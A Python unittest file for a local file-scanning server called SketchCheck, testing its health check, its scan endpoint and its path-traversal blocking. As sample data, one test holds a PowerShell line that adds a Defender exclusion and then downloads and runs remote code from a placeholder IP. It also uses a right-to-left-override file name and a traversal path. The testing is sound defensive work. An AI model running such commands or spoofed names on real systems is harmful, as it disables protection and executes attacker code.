import json
import threading
import unittest
import urllib.error
import urllib.parse
import urllib.request

from sketchcheck.server import create_server


class TestSketchCheckServer(unittest.TestCase):
    def setUp(self):
        self.server = create_server("127.0.0.1", 0, check_sig=False)
        self.port = self.server.server_address[1]
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()
        self.base = f"http://127.0.0.1:{self.port}"

    def tearDown(self):
        self.server.shutdown()
        self.server.server_close()
        self.thread.join(timeout=2)

    def test_health_and_dashboard_html(self):
        with urllib.request.urlopen(f"{self.base}/api/health") as resp:
            data = json.loads(resp.read().decode("utf-8"))
            self.assertTrue(data["ok"])
        with urllib.request.urlopen(f"{self.base}/") as resp:
            html = resp.read().decode("utf-8")
            self.assertIn("SketchCheck", html)

    def test_scan_endpoint_with_unicode_and_suspicious_script(self):
        payload = b"Add-MpPreference -ExclusionPath C:\\Users\nInvoke-Expression (New-Object Net.WebClient).DownloadString('http://1.2.3.4/x')"
        req = urllib.request.Request(
            f"{self.base}/api/scan",
            data=payload,
            headers={
                "X-File-Name": urllib.parse.quote("update\u202eexe.ps1"),
                "Content-Type": "application/octet-stream",
            },
            method="POST",
        )
        with urllib.request.urlopen(req) as resp:
            self.assertEqual(resp.status, 200)
            report = json.loads(resp.read().decode("utf-8"))
            self.assertEqual(report["color"], "red")
            self.assertIn("\u202e", report["file"]["name"])

    def test_static_path_traversal_blocked(self):
        with self.assertRaises(urllib.error.HTTPError) as ctx:
            urllib.request.urlopen(f"{self.base}/../analyzer.py")
        self.assertIn(ctx.exception.code, (403, 404))
        ctx.exception.close()


if __name__ == "__main__":
    unittest.main()
